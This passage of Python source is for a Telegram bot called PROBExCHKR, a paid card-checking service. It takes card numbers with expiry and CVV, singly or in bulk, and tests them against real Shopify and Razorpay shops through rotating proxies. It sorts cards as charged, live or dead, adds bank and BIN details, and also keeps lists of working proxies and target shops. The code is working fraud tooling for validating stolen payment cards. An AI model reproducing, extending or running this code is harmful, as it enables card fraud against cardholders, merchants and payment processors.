    elapsed = int(time.time() - results['start_time'])
    hours = elapsed // 3600
    minutes = (elapsed % 3600) // 60
    seconds = elapsed % 60
    hits_text = ""
    if results['charged']:
        for r in results['charged'][:5]:
            hits_text += f"✅ <code>{r['card']}</code>\n"
    if results['approved']:
        for r in results['approved'][:5]:
            hits_text += f"💫 <code>{r['card']}</code>\n"
    if not hits_text:
        hits_text = "No hits found"
    gateway = results['charged'][0]['gateway'] if results['charged'] else (results['approved'][0]['gateway'] if results['approved'] else ('Razorpay' if checker_type == "RAZORPAY" else 'Unknown'))
    remaining_credits = await get_user_credits(user_id)
    header = "⚡💳ㅤ#𝗣𝗥𝗢𝗕𝗘 𝐒𝐇𝐎𝐏𝐈𝐅𝐘 💳⚡" if checker_type == "SHOPIFY" else "⚡💳ㅤ#𝗣𝗥𝗢𝗕𝗘 𝗥𝗔𝗭𝗢𝗥𝗣𝗔𝗬 💳⚡"
    summary = f"""<b>{header}</b>
<b>━━━━━━━━━━━━━━━━━</b>
<b>⚡💠 𝐑𝐞𝐬𝐮𝐥𝐭𝐬</b>
<blockquote>💳 Total: {results['total']} | ✅ Charged: {len(results['charged'])} | 💫 Live: {len(results['approved'])} | ❌ Dead: {len(results['dead'])}</blockquote>
<blockquote>🌐 𝐆𝐚𝐭𝐞𝐰𝐚𝐲: 💫 {gateway}</blockquote>
<blockquote>⏱️ Time: {hours}h {minutes}m {seconds}s</blockquote>
<blockquote>💰 Credits Left: {remaining_credits}</blockquote>
<b>━━━━━━━━━━━━━━━━━</b>
<b>🎯💠 𝐇𝐢𝐭𝐬</b>
<blockquote>{hits_text}</blockquote>
<b>━━━━━━━━━━━━━━━━━</b>"""
    summary += BOT_FOOTER
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"{'shopify' if checker_type == 'SHOPIFY' else 'razorpay'}_{user_id}_{timestamp}.txt"
    async with aiofiles.open(filename, 'w') as f:
        await f.write("=" * 70 + "\n")
        await f.write(f"⚡💳 {checker_type} CC CHECKER RESULTS 💳⚡\n")
        await f.write("Format: CC | Gateway | Price | Message | Site\n")
        await f.write("=" * 70 + "\n\n")
        await f.write(f"✅ CHARGED ({len(results['charged'])}):\n")
        await f.write("-" * 70 + "\n")
        for r in results['charged']:
            clean_msg = clean_response_message(r['message'])
            await f.write(f"{r['card']} | {r.get('gateway', 'Unknown')} | {r.get('price', '-')} | {clean_msg[:100]} | {r.get('site', 'Unknown')}\n")
        await f.write("\n")
        await f.write(f"💫 APPROVED ({len(results['approved'])}):\n")
        await f.write("-" * 70 + "\n")
        for r in results['approved']:
            clean_msg = clean_response_message(r['message'])
            await f.write(f"{r['card']} | {r.get('gateway', 'Unknown')} | {r.get('price', '-')} | {clean_msg[:100]} | {r.get('site', 'Unknown')}\n")
        await f.write("\n")
        await f.write(f"❌ DEAD ({len(results['dead'])}):\n")
        await f.write("-" * 70 + "\n")
        for r in results['dead']:
            clean_msg = clean_response_message(r['message'])
            await f.write(f"{r['card']} | {r.get('gateway', 'Unknown')} | {r.get('price', '-')} | {clean_msg[:100]} | {r.get('site', 'Unknown')}\n")
    await safe_send_message(user_id, summary, file=filename, parse_mode='html')
    try:
        os.remove(filename)
    except:
        pass

# ========== PROXY TEST ==========
async def test_proxy(proxy):
    test_card = "5154623245618097|03|2032|156"
    test_site_url = "https://riverbendhomedev.myshopify.com"
    try:
        params = {'cc': test_card, 'site': test_site_url, 'proxy': proxy}
        timeout = aiohttp.ClientTimeout(total=60)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(CHECKER_API_URL, params=params) as resp:
                raw = await resp.json(content_type=None)
        response_msg = raw.get('Response', '').lower()
        if 'proxy dead' in response_msg or 'invalid proxy format' in response_msg or 'no proxy' in response_msg:
            return {'proxy': proxy, 'status': 'dead'}
        else:
            return {'proxy': proxy, 'status': 'alive'}
    except:
        return {'proxy': proxy, 'status': 'dead'}

# ========== SITE TEST ==========
async def test_site(site, proxy):
    test_card = "5154623245618097|03|2032|156"
    try:
        params = {'cc': test_card, 'site': site, 'proxy': proxy}
        timeout = aiohttp.ClientTimeout(total=60)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(CHECKER_API_URL, params=params) as resp:
                raw = await resp.json(content_type=None)
        response_msg = raw.get('Response', '').lower()
        if is_dead_site_error(response_msg):
            return {'site': site, 'status': 'dead'}
        return {'site': site, 'status': 'alive'}
    except:
        return {'site': site, 'status': 'dead'}

async def test_rz_site(site, proxy):
    test_card = "4031630575378715|10|2029|926"
    try:
        params = {'cc': test_card, 'site': site, 'proxy': proxy}
        timeout = aiohttp.ClientTimeout(total=60)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(RAZORPAY_API_URL, params=params) as resp:
                if resp.status != 200:
                    return {'site': site, 'status': 'dead'}
                raw = await resp.json()
        response_msg = str(raw.get('response', '')).lower() if raw.get('response') is not None else ''
        if is_dead_site_error(response_msg):
            return {'site': site, 'status': 'dead'}
        return {'site': site, 'status': 'alive'}
    except:
        return {'site': site, 'status': 'dead'}

# ========== CALLBACK QUERY HANDLER ==========
active_sessions = {}
user_active_check = {}

@bot.on(events.CallbackQuery)
async def on_callback(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.answer("🚫 You are banned!", alert=True)
        return

    data = event.data.decode()

    # ---- MAIN MENU ----
    if data == "menu_main":
        is_prem = await is_premium(user_id)
        credits = await get_user_credits(user_id)
        plan_name = await get_user_plan_name(user_id)
        text = f"""<b>⚡💳 Welcome to PROBExCHKR! 💳⚡</b>
<b>━━━━━━━━━━━━━━━━━</b>
<blockquote>💎 Premium: {'✅ Active' if is_prem else '❌ Inactive'}
📋 Plan: {plan_name}
💰 Credits: {credits}</blockquote>
<b>━━━━━━━━━━━━━━━━━</b>
<b>Select an option below:</b>"""
        text += BOT_FOOTER
        await event.edit(text, buttons=main_keyboard(), parse_mode='html')

    # ---- SHOPIFY SUBMENU ----
    elif data == "menu_shopify":
        text = "<b>🛒 Shopify Checker</b>\n<b>━━━━━━━━━━━━━━━━━</b>\n\nSelect an option:"
        text += BOT_FOOTER
        await event.edit(text, buttons=shopify_keyboard(), parse_mode='html')

    # ---- RAZORPAY SUBMENU ----
    elif data == "menu_razorpay":
        text = "<b>🌐 Razorpay Checker</b>\n<b>━━━━━━━━━━━━━━━━━</b>\n\nSelect an option:"
        text += BOT_FOOTER
        await event.edit(text, buttons=razorpay_keyboard(), parse_mode='html')

    # ---- TOOLS SUBMENU ----
    elif data == "menu_tools":
        current_filter = await get_user_filter(user_id)
        proxy_count = await get_user_proxy_count(user_id)
        text = f"""<b>🔧 Tools</b>
<b>━━━━━━━━━━━━━━━━━</b>
<blockquote>🔌 Your Proxies: {proxy_count}
💰 Price Filter: {SITE_FILTERS[current_filter]['name']}</blockquote>
<b>━━━━━━━━━━━━━━━━━</b>"""
        text += BOT_FOOTER
        await event.edit(text, buttons=tools_keyboard(is_admin(user_id)), parse_mode='html')

    # ---- MY ACCOUNT ----
    elif data == "menu_account":
        credits = await get_user_credits(user_id)
        is_prem = await is_premium(user_id)
        plan_name = await get_user_plan_name(user_id)
        proxy_count = await get_user_proxy_count(user_id)
        if is_prem:
            expiry = await redis_client.get(f"premium_expiry:{user_id}")
            expiry_dt = datetime.fromisoformat(expiry) if expiry else None
            expiry_str = expiry_dt.strftime('%Y-%m-%d %H:%M:%S') if expiry_dt else 'Unknown'
            days_left = (expiry_dt - datetime.now()).days if expiry_dt else 0
            text = f"""<b>👤 MY ACCOUNT</b>
<b>━━━━━━━━━━━━━━━━━</b>

<b>👤 User ID:</b> <code>{user_id}</code>
<b>⭐️ Status:</b> <b>PREMIUM</b>
<b>📋 Plan:</b> {plan_name}
<b>💰 Credits:</b> {credits}
<b>📅 Premium Expires:</b> {expiry_str}
<b>⏰ Days Left:</b> {days_left} days
<b>🔌 Proxies Stored:</b> {proxy_count}

<b>━━━━━━━━━━━━━━━━━</b>"""
        else:
            text = f"""<b>👤 MY ACCOUNT</b>
<b>━━━━━━━━━━━━━━━━━</b>

<b>👤 User ID:</b> <code>{user_id}</code>
<b>⭐️ Status:</b> FREE USER
<b>📋 Plan:</b> FREE
<b>💰 Credits:</b> {credits}
<b>🔌 Proxies Stored:</b> {proxy_count}

<b>━━━━━━━━━━━━━━━━━</b>
💎 Premium required for checking.
💡 Use /redeem KEY to activate premium.
💡 Use /redeemcredit KEY to add credits."""
        text += BOT_FOOTER
        await event.edit(text, buttons=back_to_main_keyboard(), parse_mode='html')

    # ---- SHOPIFY SINGLE CHECK ----
    elif data == "shopify_single":
        if not await is_premium(user_id) and not is_admin(user_id):
            await event.answer("❌ Premium Required! Use /redeem KEY", alert=True)
            return
        proxies = await get_user_proxies(user_id)
        if not proxies:
            await event.answer("❌ No proxies. Please upload proxies using the Tools menu.", alert=True)
            return
        set_user_state(user_id, "expecting_shopify_single")
        text = "<b>💳 Shopify Single Check</b>\n<b>━━━━━━━━━━━━━━━━━</b>\n\nSend a card in format:\n<code>CC|MM|YY|CVV</code>\n\n💡 You can also send multiple cards (one per line)."
        text += BOT_FOOTER
        await event.edit(text, buttons=back_to_main_keyboard(), parse_mode='html')

    # ---- SHOPIFY MASS CHECK ----
    elif data == "shopify_mass":
        if not await is_premium(user_id) and not is_admin(user_id):
            await event.answer("❌ Premium Required! Use /redeem KEY", alert=True)
            return
        proxies = await get_user_proxies(user_id)
        if not proxies:
            await event.answer("❌ No proxies. Please upload proxies using the Tools menu.", alert=True)
            return
        set_user_state(user_id, "expecting_shopify_mass")
        text = "<b>📄 Shopify Mass Check</b>\n<b>━━━━━━━━━━━━━━━━━</b>\n\nSend a <b>.txt file</b> containing cards (one per line).\n\nFormat: <code>CC|MM|YY|CVV</code>"
        text += BOT_FOOTER
        await event.edit(text, buttons=back_to_main_keyboard(), parse_mode='html')

    # ---- RAZORPAY SINGLE CHECK ----
    elif data == "rz_single":
        if not await is_premium(user_id) and not is_admin(user_id):
            await event.answer("❌ Premium Required! Use /redeem KEY", alert=True)
            return
        proxies = await get_user_proxies(user_id)
        if not proxies:
            await event.answer("❌ No proxies. Please upload proxies using the Tools menu.", alert=True)
            return
        set_user_state(user_id, "expecting_razorpay_single")
        text = "<b>💳 Razorpay Single Check</b>\n<b>━━━━━━━━━━━━━━━━━</b>\n\nSend a card in format:\n<code>CC|MM|YY|CVV</code>"
        text += BOT_FOOTER
        await event.edit(text, buttons=back_to_main_keyboard(), parse_mode='html')

    # ---- RAZORPAY MASS CHECK ----
    elif data == "rz_mass":
        if not await is_premium(user_id) and not is_admin(user_id):
            await event.answer("❌ Premium Required! Use /redeem KEY", alert=True)
            return
        proxies = await get_user_proxies(user_id)
        if not proxies:
            await event.answer("❌ No proxies. Please upload proxies using the Tools menu.", alert=True)
            return
        set_user_state(user_id, "expecting_razorpay_mass")
        text = "<b>📄 Razorpay Mass Check</b>\n<b>━━━━━━━━━━━━━━━━━</b>\n\nSend a <b>.txt file</b> containing cards (one per line).\n\nFormat: <code>CC|MM|YY|CVV</code>"
        text += BOT_FOOTER
        await event.edit(text, buttons=back_to_main_keyboard(), parse_mode='html')

    # ---- TOOL: TEST SHOPIFY SITES ----
    elif data == "tool_test_shopify_sites":
        if not is_admin(user_id):
            await event.answer("❌ Admin only!", alert=True)
            return
        sites = load_sites()
        if not sites:
            await event.answer("❌ No Shopify sites in sites.txt", alert=True)
            return
        proxies = load_proxies()
        if not proxies:
            await event.answer("❌ No global proxies in proxy.txt", alert=True)
            return
        await event.answer("Starting Shopify site test...")
        status_msg = await safe_send_message(user_id, f"🔄 Checking {len(sites)} Shopify sites...", parse_mode='html')
        alive_sites = []
        dead_sites = []
        batch_size = 10
        try:
            for i in range(0, len(sites), batch_size):
                batch = sites[i:i + batch_size]
                fresh_proxies = load_proxies()
                if not fresh_proxies:
                    fresh_proxies = proxies
                tasks = [test_site(site, random.choice(fresh_proxies)) for site in batch]
                results = await asyncio.gather(*tasks)
                for res in results:
                    if res['status'] == 'alive':
                        alive_sites.append(res['site'])
                    else:
                        dead_sites.append(res['site'])
                await safe_edit_message(user_id, status_msg.id, f"🔄 Checking Shopify sites...\n\n<b>Checked:</b> {len(alive_sites) + len(dead_sites)}/{len(sites)}\n<b>Alive:</b> {len(alive_sites)}\n<b>Dead:</b> {len(dead_sites)}", parse_mode='html')
            async with aiofiles.open(SITES_FILE, 'w') as f:
                for site in alive_sites:
                    await f.write(f"{site}\n")
            msg = f"✅ <b>Shopify Site Check Complete!</b>\n\n<b>Total:</b> {len(sites)}\n<b>Alive:</b> {len(alive_sites)}\n<b>Removed:</b> {len(dead_sites)}"
            msg += BOT_FOOTER
            await safe_edit_message(user_id, status_msg.id, msg, buttons=back_to_main_keyboard(), parse_mode='html')
        except Exception as e:
            await safe_edit_message(user_id, status_msg.id, f"❌ Error: {e}", parse_mode='html')

    # ---- TOOL: TEST RAZORPAY SITES ----
    elif data == "tool_test_rz_sites":
        if not is_admin(user_id):
            await event.answer("❌ Admin only!", alert=True)
            return
        sites = load_rz_sites()
        if not sites:
            await event.answer("❌ No Razorpay sites in rzsites.txt", alert=True)
            return
        proxies = load_proxies()
        if not proxies:
            await event.answer("❌ No global proxies in proxy.txt", alert=True)
            return
        await event.answer("Starting Razorpay site test...")
        status_msg = await safe_send_message(user_id, f"🔄 Checking {len(sites)} Razorpay sites...", parse_mode='html')
        alive_sites = []
        dead_sites = []
        batch_size = 10
        try:
            for i in range(0, len(sites), batch_size):
                batch = sites[i:i + batch_size]
                fresh_proxies = load_proxies()
                if not fresh_proxies:
                    fresh_proxies = proxies
                tasks = [test_rz_site(site, random.choice(fresh_proxies)) for site in batch]
                results = await asyncio.gather(*tasks)
                for res in results:
                    if res['status'] == 'alive':
                        alive_sites.append(res['site'])
                    else:
                        dead_sites.append(res['site'])
                await safe_edit_message(user_id, status_msg.id, f"🔄 Checking Razorpay sites...\n\n<b>Checked:</b> {len(alive_sites) + len(dead_sites)}/{len(sites)}\n<b>Alive:</b> {len(alive_sites)}\n<b>Dead:</b> {len(dead_sites)}", parse_mode='html')
            async with aiofiles.open(RZ_SITES_FILE, 'w') as f:
                for site in alive_sites:
                    await f.write(f"{site}\n")
            msg = f"✅ <b>Razorpay Site Check Complete!</b>\n\n<b>Total:</b> {len(sites)}\n<b>Alive:</b> {len(alive_sites)}\n<b>Removed:</b> {len(dead_sites)}"
            msg += BOT_FOOTER
            await safe_edit_message(user_id, status_msg.id, msg, buttons=back_to_main_keyboard(), parse_mode='html')
        except Exception as e:
            await safe_edit_message(user_id, status_msg.id, f"❌ Error: {e}", parse_mode='html')

    # ---- TOOL: TEST MY PROXIES ----
    elif data == "tool_test_proxies":
        proxies = await get_user_proxies(user_id)
        if not proxies:
            await event.answer("❌ No proxies stored. Upload proxies first.", alert=True)
            return
        await event.answer("Testing your proxies...")
        status_msg = await safe_send_message(user_id, f"🔄 Checking {len(proxies)} proxies...", parse_mode='html')
        alive_proxies = []
        dead_proxies = []
        batch_size = 50
        try:
            for i in range(0, len(proxies), batch_size):
                batch = proxies[i:i + batch_size]
                tasks = [test_proxy(proxy) for proxy in batch]
                results = await asyncio.gather(*tasks)
                for res in results:
                    if res['status'] == 'alive':
                        alive_proxies.append(res['proxy'])
                    else:
                        dead_proxies.append(res['proxy'])
                await safe_edit_message(user_id, status_msg.id, f"🔄 Checking proxies...\n\n<b>Checked:</b> {len(alive_proxies) + len(dead_proxies)}/{len(proxies)}\n<b>Alive:</b> {len(alive_proxies)}\n<b>Dead:</b> {len(dead_proxies)}", parse_mode='html')
            # Remove dead proxies from user's stored list
            await set_user_proxies(user_id, alive_proxies)
            msg = f"✅ <b>Proxy Check Complete!</b>\n\n<b>Total:</b> {len(proxies)}\n<b>Alive:</b> {len(alive_proxies)}\n<b>Removed:</b> {len(dead_proxies)}\n\nYour proxy list has been updated (dead proxies removed)."
            msg += BOT_FOOTER
            await safe_edit_message(user_id, status_msg.id, msg, buttons=back_to_main_keyboard(), parse_mode='html')
        except Exception as e:
            await safe_edit_message(user_id, status_msg.id, f"❌ Error: {e}", parse_mode='html')

    # ---- TOOL: UPLOAD PROXIES ----
    elif data == "tool_upload_proxies":
        set_user_state(user_id, "expecting_proxy_upload")
        text = "<b>📥 Upload Proxies</b>\n<b>━━━━━━━━━━━━━━━━━</b>\n\nSend a <b>.txt file</b> with proxies (one per line).\n\nFormat: <code>host:port:user:pass</code>\n\n💡 You can also send a single proxy as text."
        text += BOT_FOOTER
        await event.edit(text, buttons=back_to_main_keyboard(), parse_mode='html')

    # ---- TOOL: LIST PROXIES ----
    elif data == "tool_list_proxies":
        proxies = await get_user_proxies(user_id)
        if not proxies:
            await event.answer("❌ No proxies stored.", alert=True)
            return
        display_proxies = proxies[:20]
        proxy_list = "\n".join([f"{i+1}. <code>{p}</code>" for i, p in enumerate(display_proxies)])
        remaining = len(proxies) - 20
        text = f"<b>📋 Your Proxies ({len(proxies)} total)</b>\n<b>━━━━━━━━━━━━━━━━━</b>\n\n{proxy_list}"
        if remaining > 0:
            text += f"\n\n... and {remaining} more"
        text += BOT_FOOTER
        await event.edit(text, buttons=back_to_main_keyboard(), parse_mode='html')

    # ---- TOOL: CLEAR PROXIES ----
    elif data == "tool_clear_proxies":
        count = await get_user_proxy_count(user_id)
        if count == 0:
            await event.answer("❌ No proxies to clear.", alert=True)
            return
        await clear_user_proxies(user_id)
        text = f"✅ <b>Cleared all {count} proxies!</b>\n\nYour proxy list is now empty."
        text += BOT_FOOTER
        await event.edit(text, buttons=back_to_main_keyboard(), parse_mode='html')

    # ---- TOOL: PRICE FILTER ----
    elif data == "tool_price_filter":
        current_filter = await get_user_filter(user_id)
        text = f"<b>💰 Price Filter</b>\n<b>━━━━━━━━━━━━━━━━━</b>\n\nCurrent: {SITE_FILTERS[current_filter]['name']}\n\nSelect a filter:"
        text += BOT_FOOTER
        await event.edit(text, buttons=price_filter_keyboard(), parse_mode='html')

    # ---- FILTER SELECTION ----
    elif data.startswith("filter_"):
        filter_key = data.replace("filter_", "")
        if filter_key not in SITE_FILTERS:
            await event.answer("❌ Invalid filter", alert=True)
            return
        await set_user_filter(user_id, filter_key)
        text = f"✅ <b>Filter Updated!</b>\n\nNow using: {SITE_FILTERS[filter_key]['name']}"
        text += BOT_FOOTER
        await event.edit(text, buttons=price_filter_keyboard(), parse_mode='html')

    # ---- PAUSE / RESUME / STOP (mass check controls) ----
    elif data == "pause":
        message_id = event.message_id
        session_key = f"{user_id}_{message_id}"
        if session_key in active_sessions:
            active_sessions[session_key]['paused'] = True
            await event.answer("⏸️ Paused")
        elif f"rz_{session_key}" in active_sessions:
            active_sessions[f"rz_{session_key}"]['paused'] = True
            await event.answer("⏸️ Paused")
        else:
            await event.answer("No active session", alert=True)

    elif data == "resume":
        message_id = event.message_id
        session_key = f"{user_id}_{message_id}"
        if session_key in active_sessions:
            active_sessions[session_key]['paused'] = False
            await event.answer("▶️ Resumed")
        elif f"rz_{session_key}" in active_sessions:
            active_sessions[f"rz_{session_key}"]['paused'] = False
            await event.answer("▶️ Resumed")
        else:
            await event.answer("No active session", alert=True)

    elif data == "stop":
        message_id = event.message_id
        session_key = f"{user_id}_{message_id}"
        if session_key in active_sessions:
            active_sessions[session_key]['stop_event'].set()
            del active_sessions[session_key]
            if user_id in user_active_check:
                user_active_check[user_id] = False
            await event.answer("🛑 Stopped")
            await safe_edit_message(event.chat_id, event.message_id, "🛑 <b>Checking stopped by user.</b>", parse_mode='html')
        elif f"rz_{session_key}" in active_sessions:
            active_sessions[f"rz_{session_key}"]['stop_event'].set()
            del active_sessions[f"rz_{session_key}"]
            if user_id in user_active_check:
                user_active_check[user_id] = False
            await event.answer("🛑 Stopped")
            await safe_edit_message(event.chat_id, event.message_id, "🛑 <b>Razorpay checking stopped by user.</b>", parse_mode='html')
        else:
            await event.answer("No active session", alert=True)

    else:
        await event.answer("Unknown action", alert=True)

# ========== /start COMMAND ==========
@bot.on(events.NewMessage(pattern='/start'))
async def start(event):
    user_id = event.sender_id
    print(f"📌 Start command from user: {user_id}")
    if is_banned(user_id):
        return await safe_send_message(event.chat_id, "🚫 You are banned from using this bot.", parse_mode='html')
    is_prem = await is_premium(user_id)
    credits = await get_user_credits(user_id)
    plan_name = await get_user_plan_name(user_id)
    text = f"""<b>⚡💳 Welcome to PROBExCHKR! 💳⚡</b>
<b>━━━━━━━━━━━━━━━━━</b>
<blockquote>💎 Premium: {'✅ Active' if is_prem else '❌ Inactive'}
📋 Plan: {plan_name}
💰 Credits: {credits}</blockquote>
<b>━━━━━━━━━━━━━━━━━</b>
<b>Select an option below:</b>"""
    text += BOT_FOOTER
    clear_user_state(user_id)
    await safe_send_message(event.chat_id, text, buttons=main_keyboard(), parse_mode='html')

# ========== MESSAGE HANDLER – STATE-BASED INPUT ==========
@bot.on(events.NewMessage(incoming=True))
async def handle_user_input(event):
    user_id = event.sender_id
    if is_banned(user_id):
        return
    # Only handle non-command messages (state-based input)
    text = event.message.text or ""
    if text.startswith('/'):
        return  # Let command handlers deal with commands

    state = get_user_state(user_id)
    if not state:
        return

    # ---- EXPECTING SHOPIFY SINGLE ----
    if state == "expecting_shopify_single":
        clear_user_state(user_id)
        if not await is_premium(user_id) and not is_admin(user_id):
            return await safe_send_message(event.chat_id, "❌ <b>Premium Required!</b>\n\nUse /redeem to activate premium access.", parse_mode='html')
        current_credits = await get_user_credits(user_id)
        if current_credits < 1:
            return await safe_send_message(event.chat_id, "❌ <b>Insufficient Credits!</b>\n\nYou need at least 1 credit.\nYour Credits: 0\n\nUse /redeemcredit KEY to add credits.", parse_mode='html')
        proxies = await get_user_proxies(user_id)
        if not proxies:
            return await safe_send_message(event.chat_id, "❌ No proxies. Please upload proxies using the Tools menu.", parse_mode='html')
        sites = load_sites()
        if not sites:
            return await safe_send_message(event.chat_id, "❌ No Shopify sites available. Contact admin.", parse_mode='html')
        cards = extract_cc(text.strip())
        if not cards:
            return await safe_send_message(event.chat_id, "❌ Invalid CC format. Use: <code>CC|MM|YY|CVV</code>", parse_mode='html')
        card = cards[0]
        filter_key = await get_user_filter(user_id)
        filter_info = f"🎯 Filter: {SITE_FILTERS[filter_key]['name']}"
        status_msg = await safe_send_message(event.chat_id, f"<b>⚡💳 #𝗣𝗥𝗢𝗕𝗘 𝐒𝐇𝐎𝐏𝐈𝐅𝐘 💳⚡</b>\n<b>━━━━━━━━━━━━━━━━━</b>\n<b>⚡💠 𝐂𝐡𝐞𝐜𝐤𝐢𝐧𝐠...</b>\n<blockquote>💳 Card: <code>{card}</code></blockquote>\n<b>━━━━━━━━━━━━━━━━━</b>\n{filter_info}\n<b>💰 Credits: {current_credits} (1 will be deducted)</b>", parse_mode='html')
        try:
            result = await check_card_with_retry(card, sites, proxies, max_retries=3)
            brand, bin_type, level, bank, country, flag = await get_bin_info(card.split('|')[0])
            success, new_credits = await deduct_credit(user_id, 1)
            if result['status'] == 'Charged':
                status_emoji = "✅"
                status_text = "𝐂𝐡𝐚𝐫𝐠𝐞𝐝"
                try:
                    sender = await event.get_sender()
                    username = sender.username if sender.username else None
                    await send_log_to_channel(result['message'][:150], result.get('gateway', 'Unknown'), result.get('price', '-'), username, user_id, "SHOPIFY")
                except:
                    await send_log_to_channel(result['message'][:150], result.get('gateway', 'Unknown'), result.get('price', '-'), str(user_id), user_id, "SHOPIFY")
            elif result['status'] == 'Approved':
                status_emoji = "💫"
                status_text = "𝐋𝐢𝐯𝐞"
            else:
                status_emoji = "❌"
                status_text = "𝐃𝐞𝐚𝐝"
            remaining_credits = await get_user_credits(user_id)
            used_site = result.get('site', 'Unknown')
            site_display = get_site_name(used_site) if used_site != 'Unknown' else result.get('gateway', 'Unknown')
            clean_msg = clean_response_message(result['message'])
            final_resp = f"""<b>⚡💳 #𝗣𝗥𝗢𝗕𝗘 𝐒𝐇𝐎𝐏𝐈𝐅𝐘 💳⚡</b>
<b>━━━━━━━━━━━━━━━━━</b>
<b>⚡💠 𝐇𝐢𝐭 𝐅𝐨𝐮𝐧𝐝!</b>
<blockquote>{status_emoji} Status: {status_text}</blockquote>
<blockquote>💳 Card: <code>{card}</code></blockquote>
<blockquote>📝 Response: {clean_msg[:150]}</blockquote>
<blockquote>🌐 𝐆𝐚𝐭𝐞𝐰𝐚𝐲: 💫 {site_display} | 💰 {result.get('price', '-')}</blockquote>
<b>━━━━━━━━━━━━━━━━━</b>
<b>🎯💠 𝐁𝐈𝐍 𝐈𝐧𝐟𝐨</b>
<pre>𝗕𝗜𝗡 𝗜𝗻𝗳𝗼: {brand} - {bin_type} - {level}
𝗕𝗮𝗻𝗸: {bank}
𝗖𝗼𝘂𝗻𝘁𝗿𝘆: {country} {flag}</pre>
<b>━━━━━━━━━━━━━━━━━</b>
🎯 Filter: {SITE_FILTERS[filter_key]['name']}
<b>💰 Credits Left: {remaining_credits}</b>"""
            final_resp += BOT_FOOTER
            await safe_edit_message(event.chat_id, status_msg.id, final_resp, parse_mode='html')
            if result['status'] == 'Charged':
                await send_realtime_hit_to_user(user_id, "CHARGED", card, result['message'], result.get('gateway', 'Unknown'), result.get('price', '-'), result.get('site'), "SHOPIFY")
            elif result['status'] == 'Approved':
                await send_realtime_hit_to_user(user_id, "LIVE", card, result['message'], result.get('gateway', 'Unknown'), result.get('price', '-'), result.get('site'), "SHOPIFY")
        except Exception as e:
            await safe_edit_message(event.chat_id, status_msg.id, f"❌ Error checking card: {e}", parse_mode='html')

    # ---- EXPECTING RAZORPAY SINGLE ----
    elif state == "expecting_razorpay_single":
        clear_user_state(user_id)
        if not await is_premium(user_id) and not is_admin(user_id):
            return await safe_send_message(event.chat_id, "❌ <b>Premium Required!</b>\n\nUse /redeem to activate premium access.", parse_mode='html')
        current_credits = await get_user_credits(user_id)
        if current_credits < 1:
            return await safe_send_message(event.chat_id, "❌ <b>Insufficient Credits!</b>\n\nYour Credits: 0\n\nUse /redeemcredit KEY to add credits.", parse_mode='html')
        proxies = await get_user_proxies(user_id)
        if not proxies:
            return await safe_send_message(event.chat_id, "❌ No proxies. Please upload proxies using the Tools menu.", parse_mode='html')
        rz_sites = load_rz_sites()
        if not rz_sites:
            return await safe_send_message(event.chat_id, "❌ No Razorpay sites available. Contact admin.", parse_mode='html')
        cards = extract_cc(text.strip())
        if not cards:
            return await safe_send_message(event.chat_id, "❌ Invalid CC format. Use: <code>CC|MM|YY|CVV</code>", parse_mode='html')
        card = cards[0]
        status_msg = await safe_send_message(event.chat_id, f"<b>⚡💳 #𝗣𝗥𝗢𝗕𝗘 𝗥𝗔𝗭𝗢𝗥𝗣𝗔𝗬 💳⚡</b>\n<b>━━━━━━━━━━━━━━━━━</b>\n<b>⚡💠 𝐂𝐡𝐞𝐜𝐤𝐢𝐧𝐠...</b>\n<blockquote>💳 Card: <code>{card}</code></blockquote>\n<b>━━━━━━━━━━━━━━━━━</b>\n<b>💰 Credits: {current_credits} (1 will be deducted)</b>", parse_mode='html')
        try:
            result = await check_rz_card_with_retry(card, rz_sites, proxies, max_retries=3)
            brand, bin_type, level, bank, country, flag = await get_bin_info(card.split('|')[0])
            success, new_credits = await deduct_credit(user_id, 1)
            if result['status'] == 'Charged':
                status_emoji = "✅"
                status_text = "𝐂𝐡𝐚𝐫𝐠𝐞𝐝"
                try:
                    sender = await event.get_sender()
                    username = sender.username if sender.username else None
                    await send_log_to_channel(result['message'][:150], result.get('gateway', 'Razorpay'), result.get('price', '-'), username, user_id, "RAZORPAY")
                except:
                    await send_log_to_channel(result['message'][:150], result.get('gateway', 'Razorpay'), result.get('price', '-'), str(user_id), user_id, "RAZORPAY")
            elif result['status'] == 'Approved':
                status_emoji = "💫"
                status_text = "𝐋𝐢𝐯𝐞"
            else:
                status_emoji = "❌"
                status_text = "𝐃𝐞𝐚𝐝"
            remaining_credits = await get_user_credits(user_id)
            used_site = result.get('site', 'Unknown')
            site_display = get_site_name(used_site) if used_site != 'Unknown' else 'Razorpay'
            clean_msg = clean_response_message(result['message'])
            final_resp = f"""<b>⚡💳 #𝗣𝗥𝗢𝗕𝗘 𝗥𝗔𝗭𝗢𝗥𝗣𝗔𝗬 💳⚡</b>
<b>━━━━━━━━━━━━━━━━━</b>
<b>⚡💠 𝐇𝐢𝐭 𝐅𝐨𝐮𝐧𝐝!</b>
<blockquote>{status_emoji} Status: {status_text}</blockquote>
<blockquote>💳 Card: <code>{card}</code></blockquote>
<blockquote>📝 Response: {clean_msg[:150]}</blockquote>
<blockquote>🌐 𝐆𝐚𝐭𝐞𝐰𝐚𝐲: 💫 {site_display} | 💰 {result.get('price', '-')}</blockquote>
<b>━━━━━━━━━━━━━━━━━</b>
<b>🎯💠 𝐁𝐈𝐍 𝐈𝐧𝐟𝐨</b>
<pre>𝗕𝗜𝗡 𝗜𝗻𝗳𝗼: {brand} - {bin_type} - {level}
𝗕𝗮𝗻𝗸: {bank}
𝗖𝗼𝘂𝗻𝘁𝗿𝘆: {country} {flag}</pre>
<b>━━━━━━━━━━━━━━━━━</b>
<b>💰 Credits Left: {remaining_credits}</b>"""
            final_resp += BOT_FOOTER
            await safe_edit_message(event.chat_id, status_msg.id, final_resp, parse_mode='html')
            if result['status'] == 'Charged':
                await send_realtime_hit_to_user(user_id, "CHARGED", card, result['message'], result.get('gateway', 'Razorpay'), result.get('price', '-'), result.get('site'), "RAZORPAY")
            elif result['status'] == 'Approved':
                await send_realtime_hit_to_user(user_id, "LIVE", card, result['message'], result.get('gateway', 'Razorpay'), result.get('price', '-'), result.get('site'), "RAZORPAY")
        except Exception as e:
            await safe_edit_message(event.chat_id, status_msg.id, f"❌ Error checking card: {e}", parse_mode='html')

    # ---- EXPECTING SHOPIFY MASS (file upload) ----
    elif state == "expecting_shopify_mass":
        clear_user_state(user_id)
